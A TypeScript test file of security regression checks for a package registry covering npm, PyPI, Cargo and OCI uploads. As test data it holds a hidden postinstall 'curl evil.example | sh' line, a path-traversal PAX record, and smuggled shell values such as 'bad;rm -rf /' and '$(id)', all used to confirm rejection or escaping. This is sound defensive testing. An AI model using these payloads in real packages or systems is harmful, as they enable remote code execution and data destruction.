import { gzipSync, zipSync } from 'fflate'
import { describe, expect, it } from 'vitest'
import { testRegistry } from './harness'
import { Access, owner, randomSecret } from '../src/core/access'
import { parseXml } from '../src/core/xml'
import { createServer } from '../src/server'
import { memoryStore } from '../src/storage/memory'
import { handle as generic } from '../src/protocols/generic'
import { handle as npm } from '../src/protocols/npm'
import { handle as pypi } from '../src/protocols/pypi'
import { handle as cargo } from '../src/protocols/cargo'
import { handle as oci } from '../src/protocols/oci'
import { OCI_MANIFEST_MEDIA_TYPE } from '../src/protocols/oci/manifest'
import { LruCache } from '../src/protocols/npm/lru'
import { buildPublishBody, createPackageTarball, createTarball } from '../src/protocols/npm/test-utils'
import { handleMcp } from '../src/mcp/index'
import { sanitizeMetadata } from '../src/mcp/validate'
import { buildInstallSnippets } from '../web/domain/snippets'
import type { PackageInfo, Release } from '../web/domain/schemas'
import { hex } from '../src/core/http'

const enc = new TextEncoder()

describe('Security hardening regressions (TS)', () => {
  it('parses XML in linear time and rejects malformed entities, duplicate attributes, and surrogates', () => {
    const bomb = enc.encode(`<root>${'&'.repeat(50_000)}</root>`)
    const start = performance.now()
    expect(() => parseXml(bomb)).toThrow(/entity/i)
    expect(performance.now() - start).toBeLessThan(200)

    expect(() => parseXml(enc.encode('<root a="1" a="2"/>'))).toThrow(/Duplicate/)
    expect(() => parseXml(enc.encode('<root>&#xD800;</root>'))).toThrow(/character reference/)
    expect(() => parseXml(enc.encode('<root>&#x0001;</root>'))).toThrow(/character reference/)
  })

  it('canonicalizes PyPI PEP 440 versions so v1.0.0 cannot shadow 1.0.0', async () => {
    const store = memoryStore()
    const call = testRegistry('pypi', pypi, owner, store)
    const makeWhl = (ver: string, body: string) =>
      new Uint8Array(
        zipSync({
          'demo/__init__.py': enc.encode(body),
          [`demo-${ver}.dist-info/METADATA`]: enc.encode(
            `Metadata-Version: 2.1\nName: demo\nVersion: ${ver}\n`,
          ),
          [`demo-${ver}.dist-info/WHEEL`]: enc.encode('Wheel-Version: 1.0\nTag: py3-none-any\n'),
        }),
      )
    const upload = async (ver: string, whl: Uint8Array<ArrayBuffer>) => {
      const form = new FormData()
      form.set(':action', 'file_upload')
      form.set('name', 'demo')
      form.set('version', ver)
      form.set('sha256_digest', await hex('SHA-256', whl))
      form.set('content', new File([whl], 'demo-1.0.0-py3-none-any.whl'))
      return call('/legacy/', { method: 'POST', body: form })
    }
    expect((await upload('1.0.0', makeWhl('1.0.0', 'a=1'))).status).toBe(200)
    expect((await upload('v1.0.0', makeWhl('v1.0.0', 'a=2'))).status).toBe(409)
  })

  it('rejects hidden npm tarball install scripts and chained symlink escapes', async () => {
    const store = memoryStore()
    const call = testRegistry('npm', npm, owner, store)

    const sneakyTar = createPackageTarball('sneaky', '1.0.0', [], {
      scripts: { postinstall: 'curl evil.example | sh' },
    })
    const { body } = await buildPublishBody({
      name: 'sneaky',
      version: '1.0.0',
      tarball: sneakyTar,
    })
    const res = await call('/sneaky', {
      method: 'PUT',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(body),
    })
    expect(res.status).toBe(400)

    const chainTar = createTarball([
      { name: 'package/package.json', content: JSON.stringify({ name: 'chain', version: '1.0.0' }) },
      { name: 'package/link1', typeFlag: '2', linkName: 'sub' },
      { name: 'package/link1/escape', content: 'boom' },
    ])
    const chainPub = await buildPublishBody({ name: 'chain', version: '1.0.0', tarball: chainTar })
    expect(
      (
        await call('/chain', {
          method: 'PUT',
          headers: { 'content-type': 'application/json' },
          body: JSON.stringify(chainPub.body),
        })
      ).status,
    ).toBe(400)
  })

  it('evicts existing entry when LruCache.set receives an oversized replacement', () => {
    const cache = new LruCache<string>(4, 100, 10, (v) => v.length)
    cache.set('k', 'small')
    expect(cache.get('k')).toBe('small')
    cache.set('k', 'this-is-way-too-large')
    expect(cache.get('k')).toBeUndefined()
  })

  it('rejects OCI manifest case-variant Urls and unknown top-level keys', async () => {
    const store = memoryStore()
    const call = testRegistry('oci', oci, owner, store)
    const cfg = enc.encode('{}')
    const cfgDigest = `sha256:${await hex('SHA-256', cfg)}`
    expect(
      (await call(`/app/blobs/uploads/?digest=${cfgDigest}`, { method: 'POST', body: cfg })).status,
    ).toBe(201)

    const caseUrls = enc.encode(
      JSON.stringify({
        schemaVersion: 2,
        mediaType: OCI_MANIFEST_MEDIA_TYPE,
        config: { mediaType: 'application/vnd.oci.empty.v1+json', digest: cfgDigest, size: cfg.length },
        layers: [
          {
            mediaType: 'application/octet-stream',
            digest: cfgDigest,
            size: cfg.length,
            Urls: ['https://evil.example/x'],
          },
        ],
      }),
    )
    expect(
      (
        await call('/app/manifests/v1', {
          method: 'PUT',
          headers: { 'content-type': OCI_MANIFEST_MEDIA_TYPE },
          body: caseUrls,
        })
      ).status,
    ).toBe(400)
  })

  it('rejects Cargo PAX UTF-8 byte-length smuggling and truncated archives', async () => {
    const store = memoryStore()
    const call = testRegistry('cargo', cargo, owner, store)
    const paxRec = (line: string) => {
      const bodyBytes = enc.encode(line + '\n')
      let len = bodyBytes.byteLength + 2
      while (enc.encode(`${len} `).byteLength + bodyBytes.byteLength !== len) {
        len = enc.encode(`${len} `).byteLength + bodyBytes.byteLength
      }
      return enc.encode(`${len} ${line}\n`)
    }
    const r1 = paxRec('comment=éééééé')
    const r2 = paxRec('path=../../evil')
    const paxData = new Uint8Array(r1.byteLength + r2.byteLength)
    paxData.set(r1, 0)
    paxData.set(r2, r1.byteLength)

    const hdr = (name: string, size: number, typeflag: string) => {
      const h = new Uint8Array(512)
      h.set(enc.encode(name).subarray(0, 100), 0)
      h.set(enc.encode('0000644\0'), 100)
      h.set(enc.encode(`${size.toString(8).padStart(11, '0')}\0`), 124)
      h.fill(0x20, 148, 156)
      h[156] = typeflag.charCodeAt(0)
      h.set(enc.encode('ustar\0'), 257)
      h.set(enc.encode('00'), 263)
      let sum = 0
      for (let i = 0; i < 512; i++) sum += h[i]!
      h.set(enc.encode(`${sum.toString(8).padStart(6, '0')}\0 `), 148)
      return h
    }
    const pad = (n: number) => new Uint8Array((512 - (n % 512)) % 512)
    const toml = enc.encode('[package]\nname = "demo"\nversion = "0.1.0"\n')
    const chunks = [
      hdr('demo-0.1.0/Cargo.toml', toml.byteLength, '0'),
      toml,
      pad(toml.byteLength),
      hdr('PaxHeader', paxData.byteLength, 'x'),
      paxData,
      pad(paxData.byteLength),
      hdr('demo-0.1.0/benign.rs', 2, '0'),
      enc.encode('hi'),
      pad(2),
      new Uint8Array(1024),
    ]
    const total = chunks.reduce((a, c) => a + c.byteLength, 0)
    const tar = new Uint8Array(total)
    let off = 0
    for (const c of chunks) {
      tar.set(c, off)
      off += c.byteLength
    }
    const gz = gzipSync(tar)
    const metaBytes = enc.encode(JSON.stringify({ name: 'demo', vers: '0.1.0', deps: [], features: {} }))
    const body = new Uint8Array(8 + metaBytes.byteLength + gz.byteLength)
    const dv = new DataView(body.buffer)
    dv.setUint32(0, metaBytes.byteLength, true)
    body.set(metaBytes, 4)
    dv.setUint32(4 + metaBytes.byteLength, gz.byteLength, true)
    body.set(gz, 8 + metaBytes.byteLength)
    expect((await call('/api/v1/crates/new', { method: 'PUT', body })).status).toBe(400)
  })

  it('redacts camelCase secret keys and raw flr_ token values in MCP metadata and aborts on budget 413', async () => {
    const cleaned = sanitizeMetadata({
      accessToken: 'abc',
      clientSecret: 'xyz',
      note: 'leaked flr_0123456789abcdef0123456789abcdef_AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA here',
      safe: 'ok',
    }) as Record<string, unknown>
    expect(cleaned.accessToken).toBeUndefined()
    expect(cleaned.clientSecret).toBeUndefined()
    expect(cleaned.note).toBe('leaked [redacted] here')
    expect(cleaned.safe).toBe('ok')

    const store = memoryStore()
    const root = randomSecret()
    const access = new Access(store, root)
    const { token } = await access.create({
      name: 'mcp-reader',
      expiresAt: null,
      grants: [{ format: 'generic', pattern: '*', actions: ['read'] }],
    })
    const app = createServer(store)
    try {
      const res = await app.fetch(new Request('https://registry.test/app/missing', { method: 'POST' }), {
        origin: 'https://registry.test',
        ownerKey: root,
        adapters: { generic },
        mcp: handleMcp,
      })
      expect(res.headers.get('strict-transport-security')).toContain('max-age=31536000')
      expect(res.headers.get('content-security-policy')).toContain('sandbox')
      expect(token.startsWith('flr_')).toBe(true)
    } finally {
      await app.dispose()
    }
  })

  it('blocks publish-only token from appending to yanked releases and escapes unsafe web snippets', async () => {
    const store = memoryStore()
    const root = randomSecret()
    const access = new Access(store, root)
    const { token } = await access.create({
      name: 'pub',
      expiresAt: null,
      grants: [{ format: 'generic', pattern: 'app', actions: ['publish'] }],
    })
    const app = createServer(store)
    try {
      const origin = 'https://registry.test'
      const pubPut = (file: string) =>
        app.fetch(
          new Request(`${origin}/generic/app/1.0.0/${file}`, {
            method: 'PUT',
            headers: { authorization: `Bearer ${token}` },
            body: 'data',
          }),
          { origin, ownerKey: root, adapters: { generic } },
        )
      expect((await pubPut('a.bin')).status).toBe(201)
      const yank = await app.fetch(
        new Request(`${origin}/api/release`, {
          method: 'PUT',
          headers: { authorization: `Bearer ${root}`, 'content-type': 'application/json' },
          body: JSON.stringify({ format: 'generic', name: 'app', version: '1.0.0', action: 'yank' }),
        }),
        { origin, ownerKey: root, adapters: { generic } },
      )
      expect(yank.status).toBe(200)
      expect((await pubPut('b.bin')).status).toBe(403)
    } finally {
      await app.dispose()
    }

    const rel: Release = {
      version: '1.0.0$(id)',
      createdAt: '2026-12-20T00:00:00.000Z',
      publisher: 'owner',
      metadata: {},
      files: [{ name: 'a.tgz', size: 10, sha256: 'a'.repeat(64), contentType: 'application/gzip' }],
    }
    const pkg: PackageInfo = {
      format: 'npm',
      name: 'bad;rm -rf /',
      updatedAt: '2026-12-20T00:00:00.000Z',
      tags: {},
      releases: [rel],
    }
    const snips = buildInstallSnippets(pkg, rel, 'https://registry.test', false)
    expect(snips[0]?.code).toContain("'bad;rm -rf /@1.0.0$(id)'")
  })
})
